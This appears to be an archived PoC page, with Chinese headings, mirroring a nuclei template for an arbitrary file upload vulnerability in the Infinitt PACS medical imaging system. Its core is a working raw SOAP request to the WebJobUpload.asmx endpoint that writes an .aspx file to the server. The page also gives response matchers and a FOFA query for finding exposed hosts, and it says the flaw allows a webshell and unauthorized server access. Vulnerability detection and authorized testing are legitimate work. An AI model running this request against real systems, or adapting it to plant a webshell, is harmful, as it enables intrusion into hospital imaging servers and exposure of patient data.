---
title: 'infinitt-pacs-file-upload: Infinitt PACS System - Arbitary File Upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Infinitt PACS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/infinitt/infinitt-pacs-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/Z4_r5ypUSvONlgjVb2j71GNbvhSPLvJAvgx5xPks-e2pQAvXsHpe9xL2KPHK-4scm4-heJYkYXoj5aJ4e-5HUI1V3AFSB8wzhIeRJMz5ie2wfJfkpw
references:
- https://pentest-tools.com/vulnerabilities-exploits/infinitt-pacs-system-arbitary-file-upload_26009
- https://www.cisa.gov/news-events/ics-medical-advisories/icsma-25-100-01
- https://s4e.io/tools/infinitt-pacs-system-arbitrary-file-upload-vulnerability
- https://www.hipaajournal.com/infinitt-pacs-vulnerabilities-2025/
- https://app.opencve.io/cve/CVE-2025-24489
- https://github.com/wy876/POC/blob/a9e4000fc76d0157b53ade916323b7b8256b17c3/%E8%8B%B1%E9%A3%9E%E8%BE%BE%E5%8C%BB%E5%AD%A6%E5%BD%B1%E5%83%8F%E5%AD%98%E6%A1%A3%E4%B8%8E%E9%80%9A%E4%BF%A1%E7%B3%BB%E7%BB%9F/%E8%8B%B1%E9%A3%9E%E8%BE%BE%E5%8C%BB%E5%AD%A6%E5%BD%B1%E5%83%8F%E5%AD%98%E6%A1%A3%E4%B8%8E%E9%80%9A%E4%BF%A1%E7%B3%BB%E7%BB%9FWebJobUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
---

# infinitt-pacs-file-upload: Infinitt PACS System - Arbitary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z4_r5ypUSvONlgjVb2j71GNbvhSPLvJAvgx5xPks-e2pQAvXsHpe9xL2KPHK-4scm4-heJYkYXoj5aJ4e-5HUI1V3AFSB8wzhIeRJMz5ie2wfJfkpw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Infinitt PACS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Infinitt PACS System is vulnerable to file upload vulnerability which allows an attacker to upload a webshell and gain unauthorized access to the server.

## PoC

```yaml
id: infinitt-pacs-file-upload

info:
  name: Infinitt PACS System - Arbitary File Upload
  author: adeljck
  severity: critical
  description: |
    Infinitt PACS System is vulnerable to file upload vulnerability which allows an attacker to upload a webshell and gain unauthorized access to the server.
  remediation: |
    Ensure that file uploads are properly validated and sanitized. Implement strict access controls and monitoring to detect and prevent unauthorized file uploads.
  reference:
    - https://github.com/wy876/POC/blob/a9e4000fc76d0157b53ade916323b7b8256b17c3/%E8%8B%B1%E9%A3%9E%E8%BE%BE%E5%8C%BB%E5%AD%A6%E5%BD%B1%E5%83%8F%E5%AD%98%E6%A1%A3%E4%B8%8E%E9%80%9A%E4%BF%A1%E7%B3%BB%E7%BB%9F/%E8%8B%B1%E9%A3%9E%E8%BE%BE%E5%8C%BB%E5%AD%A6%E5%BD%B1%E5%83%8F%E5%AD%98%E6%A1%A3%E4%B8%8E%E9%80%9A%E4%BF%A1%E7%B3%BB%E7%BB%9FWebJobUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: icon_hash="1474455751" || icon_hash="702238928"
  tags: infinitt,file-upload,intrusive,rce,vuln

variables:
  filename: "{{to_lower(rand_text_alpha(5))}}"

http:
  - raw:
      - |
        POST /webservices/WebJobUpload.asmx HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=utf-8
        Soapaction: "http://rainier/jobUpload"

        <?xml version="1.0" encoding="utf-8"?>
        <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
        <soap:Body>
        <jobUpload xmlns="http://rainier">
        <vcode>1</vcode>
        <subFolder></subFolder>
        <fileName>{{filename}}.aspx</fileName>
        <bufValue>MTIz</bufValue>
        </jobUpload>
        </soap:Body>
        </soap:Envelope>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<jobUploadResult>"

      - type: word
        part: content_type
        words:
          - "text/xml"

      - type: status
        status:
          - 200
# digest: 490a0046304402201b29ca2b8af151097ea011bdaddb3786cccb924c21f01dee9e9b13241a7658f302203cbf3b8ab6231d5e37037a2af7bee8c6e137f00eab971f6945e579defc950647:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_infinitt-pacs-file-upload-infinitt-pacs-system-arbitary-file-upload.yaml`](../../pocs/2025/2025_infinitt-pacs-file-upload-infinitt-pacs-system-arbitary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/infinitt/infinitt-pacs-file-upload.yaml
- https://pentest-tools.com/vulnerabilities-exploits/infinitt-pacs-system-arbitary-file-upload_26009
- https://www.cisa.gov/news-events/ics-medical-advisories/icsma-25-100-01
- https://s4e.io/tools/infinitt-pacs-system-arbitrary-file-upload-vulnerability
- https://www.hipaajournal.com/infinitt-pacs-vulnerabilities-2025/
- https://app.opencve.io/cve/CVE-2025-24489
- https://github.com/wy876/POC/blob/a9e4000fc76d0157b53ade916323b7b8256b17c3/%E8%8B%B1%E9%A3%9E%E8%BE%BE%E5%8C%BB%E5%AD%A6%E5%BD%B1%E5%83%8F%E5%AD%98%E6%A1%A3%E4%B8%8E%E9%80%9A%E4%BF%A1%E7%B3%BB%E7%BB%9F/%E8%8B%B1%E9%A3%9E%E8%BE%BE%E5%8C%BB%E5%AD%A6%E5%BD%B1%E5%83%8F%E5%AD%98%E6%A1%A3%E4%B8%8E%E9%80%9A%E4%BF%A1%E7%B3%BB%E7%BB%9FWebJobUpload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
